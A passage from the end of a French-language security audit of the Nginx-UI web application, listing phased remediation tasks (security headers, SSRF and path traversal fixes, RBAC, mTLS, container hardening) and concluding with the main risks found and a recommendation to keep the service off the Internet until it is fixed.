| P2 | V-11 | Ajouter les en-tetes de securite HTTP | 1j | Defense en profondeur |
| P2 | V-13 | Migrer le backup de CBC vers AES-GCM | 2j | Chiffrement authentifie |
| P2 | V-17 | Supprimer le token des parametres URL | 1j | Elimine la fuite de tokens |
| P2 | V-09 | Valider les URLs de webhook (bloquer IP privees) | 1j | Bloque le SSRF |
| P2 | V-15 | Corriger l'extraction ZIP (clean avant check) | 1j | Bloque la traversee de chemin |
| P2 | V-02 | Sandboxer l'execution des templates | 2j | Bloque l'injection de templates |
| P2 | V-18 | Assainir les messages d'erreur API | 1j | Arrete la fuite d'information |
| P2 | V-19 | Supprimer InsecureSkipVerify ou le limiter | 1j | Impose la verification TLS |

### Phase 3 : AMELIORATIONS (6-12 semaines)

| Priorite | ID | Action | Effort | Impact |
|---|---|---|---|---|
| P3 | V-21 | Implementer le RBAC (admin/operator/viewer) | 5j | Separation des privileges |
| P3 | V-22/23 | Politique de mots de passe (complexite, min 12, max 72) | 1j | Renforce les credentials |
| P3 | V-28 | Rate limiting sur verification OTP | 1j | Anti brute-force 2FA |
| P3 | V-14 | Migrer RSA vers OAEP | 1j | Meilleure securite RSA |
| P3 | V-20 | Derivation de cle avec sel pour signature backup | 1j | Renforce les signatures |
| P3 | -- | Rate limiting global sur toutes les API | 3j | Anti DoS/brute force |
| P3 | -- | Rotation automatique des tokens JWT | 2j | Reduit la fenetre d'exploitation |
| P3 | -- | Cookies avec HttpOnly/Secure/SameSite | 1j | Protection des sessions |
| P3 | V-12 | Corriger TOCTOU dans validation chemins | 2j | Securise les operations fichier |
| P3 | V-29 | Permissions fichiers config 0600 | 0.5j | Moindre privilege |

### Phase 4 : DURCISSEMENT (12+ semaines)

| Priorite | Action | Effort |
|---|---|---|
| P4 | Authentification inter-noeuds par certificats (mTLS) | 5j |
| P4 | Signature et nonces pour communication cluster | 3j |
| P4 | Versioning API | 3j |
| P4 | Prevention d'evasion conteneur Docker (seccomp, capabilities) | 3j |
| P4 | Audit de dependances automatise (CI/CD) | 1j |
| P4 | Signature des images Docker pour les mises a jour | 2j |
| P4 | 2FA obligatoire pour les comptes administrateurs | 2j |
| P4 | Deconnexion globale ("revoke all sessions") | 1j |

---

## 12. CONCLUSION

### Evaluation globale

Nginx-UI presente une **architecture de securite de fondation correcte** avec des choix techniques solides (bcrypt, JWT, 2FA multi-methodes, chiffrement en base). Cependant, **des vulnerabilites critiques** compromettent significativement la posture de securite globale.

### Risques principaux pour l'organisation

1. **Execution de code a distance** via injection de commandes (V-01) et templates (V-02) - exploitable par tout utilisateur authentifie
2. **Prise de controle de compte** via le CORS ouvert (V-04) combine a l'absence de CSRF (V-10) - exploitable sans authentification
3. **Compromission du cluster** via le secret de noeud partage et l'absence de TLS obligatoire (V-03, V-19)
4. **Fuite de credentials** via les logs (V-05) et les parametres URL (V-17)

### Recommandation finale

**Il est recommande de ne pas exposer Nginx-UI sur Internet** tant que les vulnerabilites de Phase 1 et Phase 2 ne sont pas corrigees. L'application devrait etre accessible uniquement via un VPN ou un reseau interne securise.

Apres remediation des phases 1 et 2, un **re-test de securite** devrait etre effectue avant tout deploiement en production expose.

---

*Fin du rapport - Document confidentiel*
*Panel d'experts en cybersecurite - 30 Mars 2026*
